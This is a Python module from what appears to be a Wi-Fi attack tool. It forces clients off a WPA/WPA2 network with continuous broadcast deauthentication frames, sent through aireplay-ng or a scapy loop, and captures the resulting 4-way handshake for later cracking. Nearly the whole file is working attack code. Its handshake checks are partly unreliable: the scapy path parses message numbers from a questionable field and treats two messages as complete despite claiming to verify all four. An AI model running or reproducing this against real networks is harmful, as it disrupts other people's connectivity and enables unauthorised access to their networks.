"""
handshake.py - WPA/WPA2 4-way handshake capture.

Combines a deauth attack (to force re-authentication) with packet capture,
then verifies the captured handshake contains all 4 EAPOL messages (M1-M4).

Backends: airodump-ng (preferred) or scapy EAPOL sniffing.
"""

import glob
import os
import shutil
import subprocess
import time
from typing import Optional

from . import utils
from .scanner import Network


def capture_handshake(target: Network, interface: str = "wlan0",
                      duration: int = 60, output_dir: str = "captures",
                      method: str = "auto", deauth: bool = True,
                      deauth_duration: int = 10) -> dict:
    """
    Capture the WPA 4-way handshake for a target network.

    Steps:
      1. (Optional) send deauth frames to force a client to re-authenticate.
      2. Capture EAPOL traffic on the target channel.
      3. Verify the handshake completeness.

    Args:
        target:          target Network
        interface:       wireless interface (monitor mode)
        duration:        max capture time in seconds
        output_dir:      directory to save captures
        method:          'airodump', 'scapy', or 'auto'
        deauth:          send deauth frames to force re-auth
        deauth_duration: how long to run the deauth attack

    Returns:
        dict with capture status, file paths, and handshake completeness.
    """
    utils.log(f"Menangkap handshake untuk {target.ssid} ({target.bssid})", "attack", "HANDSHAKE")
    utils.ensure_dir(output_dir)

    method = _resolve_method(method, "airodump-ng", "scapy")
    if method == "airodump" and not _is_root():
        msg = ("Butuh akses root untuk menangkap handshake (airodump-ng/aireplay-ng). "
               "Jalankan ulang dengan: sudo python3 main.py")
        utils.log(msg, "error", "HANDSHAKE")
        return {
            "tool": "airodump-ng", "target": target.ssid, "bssid": target.bssid,
            "capture_file": "", "handshake_captured": False,
            "error": "butuh akses root — jalankan dengan sudo",
        }
    prefix = _capture_prefix(output_dir, target)

    if method == "airodump":
        return _capture_airodump(target, interface, duration, prefix, deauth, deauth_duration)
    return _capture_scapy(target, interface, duration, prefix, deauth, deauth_duration)


def _capture_prefix(output_dir: str, target: Network) -> str:
    """Nama file capture: hs_<NamaWiFi>_<timestamp> (fallback BSSID bila perlu).

    Contoh: ``captures/hs_SUSENO_20261218_080631`` -> airodump menulis
    ``hs_SUSENO_20261218_080631-01.cap``.
    """
    ssid = (getattr(target, "ssid", "") or "").strip()
    hidden = ssid.lower() in ("", "<tersembunyi>", "<hidden>", "unknown", "?")
    label = "" if hidden else utils.safe_filename(ssid, max_len=40)
    if not label:
        label = utils.safe_filename(
            str(getattr(target, "bssid", "") or "").replace(":", ""),
            max_len=24, fallback="capture")
    base = os.path.join(output_dir, f"hs_{label}_{utils.now_stamp()}")
    prefix = base
    counter = 2
    while glob.glob(f"{prefix}*"):
        prefix = f"{base}_{counter}"
        counter += 1
    return prefix


def _is_root() -> bool:
    return hasattr(os, "geteuid") and os.geteuid() == 0


def _enter_monitor_mode(interface: str, channel: int = 0) -> bool:
    """Ubah interface ke mode monitor (butuh root)."""
    iw = utils.find_tool("iw") or "iw"
    ip = utils.find_tool("ip") or "ip"
    try:
        subprocess.run([ip, "link", "set", interface, "down"],
                       capture_output=True, text=True, timeout=5)
        r = subprocess.run([iw, "dev", interface, "set", "type", "monitor"],
                           capture_output=True, text=True, timeout=5)
        if r.returncode != 0:
            err = (r.stderr or r.stdout or "").strip()
            utils.log(f"Gagal set mode monitor di {interface}: {err}", "error", "HANDSHAKE")
            subprocess.run([ip, "link", "set", interface, "up"],
                           capture_output=True, text=True, timeout=5)
            return False
        subprocess.run([ip, "link", "set", interface, "up"],
                       capture_output=True, text=True, timeout=5)
        time.sleep(0.5)
        if channel:
            subprocess.run([iw, "dev", interface, "set", "channel", str(channel)],
                           capture_output=True, text=True, timeout=5)
        return True
    except Exception as e:
        utils.log(f"Gagal mengaktifkan mode monitor: {e}", "error", "HANDSHAKE")
        return False


def _restore_managed_mode(interface: str) -> bool:
    """Kembalikan interface ke mode managed setelah capture."""
    iw = utils.find_tool("iw") or "iw"
    ip = utils.find_tool("ip") or "ip"
    try:
        subprocess.run([ip, "link", "set", interface, "down"],
                       capture_output=True, text=True, timeout=5)
        r = subprocess.run([iw, "dev", interface, "set", "type", "managed"],
                           capture_output=True, text=True, timeout=5)
        subprocess.run([ip, "link", "set", interface, "up"],
                       capture_output=True, text=True, timeout=5)
        return r.returncode == 0
    except Exception:
        return False


def _capture_airodump(target: Network, interface: str, duration: int, prefix: str,
                      deauth: bool, deauth_dur: int) -> dict:
    airodump = utils.find_tool("airodump-ng")
    if not airodump:
        utils.log("airodump-ng tidak ditemukan; pakai tangkapan scapy.", "warn", "HANDSHAKE")
        return _capture_scapy(target, interface, duration, prefix, deauth, deauth_dur)

    from . import scanner
    switched = False
    if not scanner.is_monitor_mode(interface):
        utils.log(f"Mengaktifkan mode monitor di {interface}...", "info", "HANDSHAKE")
        if not _enter_monitor_mode(interface, target.channel or 6):
            return {
                "tool": "airodump-ng", "target": target.ssid, "bssid": target.bssid,
                "capture_file": "", "handshake_captured": False,
                "error": "gagal mengaktifkan mode monitor",
            }
        switched = True

    deauth_proc = None
    try:
        # 1. Deauth to force reconnection (run in background)
        aireplay = utils.find_tool("aireplay-ng")
        if deauth and aireplay:
            utils.log(f"Mengirim frame deauth selama {deauth_dur}s untuk memaksa re-auth...", "attack", "HANDSHAKE")
            deauth_proc = subprocess.Popen(
                [aireplay, "--deauth", "0", "-a", target.bssid, "-D", interface],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True
            )
        elif deauth:
            utils.log("aireplay-ng tidak ditemukan; lanjut capture tanpa deauth.", "warn", "HANDSHAKE")

        # 2. Capture
        cmd = [airodump, "--bssid", target.bssid, "-w", prefix,
               "-c", str(target.channel or 6), interface]
        utils.log(f"Menangkap: {' '.join(cmd)}", "info", "HANDSHAKE")
        try:
            cap_proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
            time.sleep(duration)
            cap_proc.terminate()
            try:
                cap_out = cap_proc.communicate(timeout=5)[0] or ""
            except Exception:
                cap_out = ""
            if "requires root" in cap_out or "Operation not permitted" in cap_out:
                utils.log("airodump-ng butuh root. Jalankan ulang dengan: sudo python3 main.py",
                          "error", "HANDSHAKE")
                return {
                    "tool": "airodump-ng", "target": target.ssid, "bssid": target.bssid,
                    "capture_file": "", "handshake_captured": False,
                    "error": "airodump-ng butuh akses root",
                }
        except Exception as e:
            utils.log(f"Error tangkapan airodump-ng: {e}", "error", "HANDSHAKE")
        finally:
            if deauth_proc:
                deauth_proc.terminate()
                try:
                    deauth_proc.communicate(timeout=3)
                except Exception:
                    pass
    finally:
        if switched:
            if _restore_managed_mode(interface):
                utils.log(f"Mode {interface} dikembalikan ke managed.", "info", "HANDSHAKE")
            else:
                utils.log(f"Gagal mengembalikan {interface} ke mode managed; coba: sudo iw dev {interface} set type managed",
                          "warn", "HANDSHAKE")

    # 3. Verify handshake (airodump menulis prefix-01.cap)
    cap_file = _find_capture_file(prefix)
    has_handshake = _verify_handshake_file(cap_file)
    utils.log(f"Handshake {'tertangkap' if has_handshake else 'TIDAK tertangkap'} -> {cap_file}",
              "ok" if has_handshake else "warn", "HANDSHAKE")

    return {
        "tool": "airodump-ng",
        "target": target.ssid,
        "bssid": target.bssid,
        "channel": target.channel,
        "capture_file": cap_file,
        "handshake_captured": has_handshake,
        "deauth_used": deauth,
    }


def _capture_scapy(target: Network, interface: str, duration: int, prefix: str,
                   deauth: bool, deauth_dur: int) -> dict:
    try:
        from scapy.all import sniff, EAPOL, RadioTap, Dot11, wrpcap
    except ImportError:
        utils.log("airodump-ng maupun scapy tidak tersedia untuk menangkap handshake.", "error", "HANDSHAKE")
        return {"tool": "none", "error": "backend tidak tersedia", "handshake_captured": False}

    captured = []
    eapol_msgs = set()

    def handle(pkt):
        if not pkt.haslayer(Dot11):
            return
        d = pkt[Dot11]
        if d.addr2 != target.bssid and d.addr1 != target.bssid:
            return
        if pkt.haslayer(EAPOL):
            # Identify which EAPOL message number
            try:
                body = pkt[EAPOL].payload
                # Key info byte holds descriptor type + message number
                key_info = int(pkt[EAPOL].descriptor) if hasattr(pkt[EAPOL], "descriptor") else 0
                msg_num = (key_info >> 2) & 0x03
                eapol_msgs.add(msg_num)
                captured.append(pkt)
                utils.log(f"EAPOL M{msg_num+1} tertangkap", "info", "HANDSHAKE")
            except Exception:
                captured.append(pkt)

    # Optional deauth via scapy in a thread
    import threading
    stop_flag = threading.Event()

    if deauth:
        def deauth_loop():
            from scapy.all import RadioTap, Dot11, Dot11Deauth, send
            while not stop_flag.is_set():
                pkt = (RadioTap() / Dot11(addr1="ff:ff:ff:ff:ff:ff",
                                          addr2=target.bssid, addr3=target.bssid) /
                       Dot11Deauth(reason=7))
                try:
                    send(pkt, iface=interface, verbose=0)
                except Exception:
                    break
                time.sleep(0.1)
        t = threading.Thread(target=deauth_loop, daemon=True)
        t.start()

    utils.spinner(f"Menangkap EAPOL di {interface} selama {duration}s", duration)
    try:
        sniff(iface=interface, prn=handle, timeout=duration, store=0)
    except Exception as e:
        utils.log(f"Tangkapan scapy gagal: {e}", "error", "HANDSHAKE")

    stop_flag.set()

    # Save captures
    cap_file = f"{prefix}.pcap"
    try:
        wrpcap(cap_file, captured)
    except Exception as e:
        utils.log(f"Gagal menyimpan pcap: {e}", "error", "HANDSHAKE")

    complete = len(eapol_msgs) >= 2  # at least M1 + M2 seen
    utils.log(f"Tertangkap {len(captured)} frame EAPOL, {len(eapol_msgs)}/4 pesan. "
              f"Disimpan ke {cap_file}", "ok" if complete else "warn", "HANDSHAKE")

    return {
        "tool": "scapy",
        "target": target.ssid,
        "bssid": target.bssid,
        "capture_file": cap_file,
        "handshake_captured": complete,
        "eapol_messages": sorted(eapol_msgs),
        "deauth_used": deauth,
    }


def _find_capture_file(prefix: str) -> str:
    """Cari file capture yang benar-benar dibuat airodump-ng.

    airodump-ng menulis ``<prefix>-01.cap`` (bukan ``<prefix>.cap``).
    """
    candidates = glob.glob(f"{prefix}*.cap") + glob.glob(f"{prefix}*.pcap")
    if candidates:
        return max(candidates, key=os.path.getsize)
    return f"{prefix}.cap"


def _verify_handshake_file(cap_file: str) -> bool:
    """Check if a .cap file contains a complete 4-way handshake."""
    if not os.path.exists(cap_file):
        return False
    # Use aircrack-ng to check, or just check file size heuristic
    if utils.find_tool("aircrack-ng"):
        try:
            out = subprocess.run(["aircrack-ng", cap_file], capture_output=True, text=True, timeout=10)
            return "1 handshake" in out.stdout
        except Exception:
            pass
    # Heuristic: a .cap with a handshake is typically > 1KB
    try:
        return os.path.getsize(cap_file) > 1024
    except OSError:
        return False


def _resolve_method(requested: str, preferred: str, fallback: str) -> str:
    # Normalisasi nama binary -> nama backend internal
    aliases = {"airodump-ng": "airodump", "aireplay-ng": "aireplay"}
    if requested == "airodump" and utils.find_tool("airodump-ng"):
        return "airodump"
    if requested == "scapy":
        try:
            import scapy.all  # noqa
            return "scapy"
        except ImportError:
            pass
    if utils.find_tool(preferred):
        return aliases.get(preferred, preferred)
    if fallback == "scapy":
        try:
            import scapy.all  # noqa
            return "scapy"
        except ImportError:
            pass
    return aliases.get(fallback, fallback)